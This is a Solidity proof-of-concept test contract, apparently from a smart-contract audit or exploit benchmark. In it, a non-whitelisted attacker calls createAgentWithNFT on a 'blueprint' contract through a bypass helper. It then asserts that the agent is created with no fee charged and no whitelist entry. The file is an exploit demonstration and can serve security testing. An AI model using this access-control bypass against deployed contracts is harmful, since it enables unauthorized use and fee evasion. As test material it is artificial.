// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);
        blueprint.setNFTContractAddress(address(nft));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(attacker, 100e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 pid = keccak256("exploit-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "agent not created");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "NFT not marked pickup");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
        assertEq(mockToken.balanceOf(attacker), 100e18, "fee was charged");
    }
}
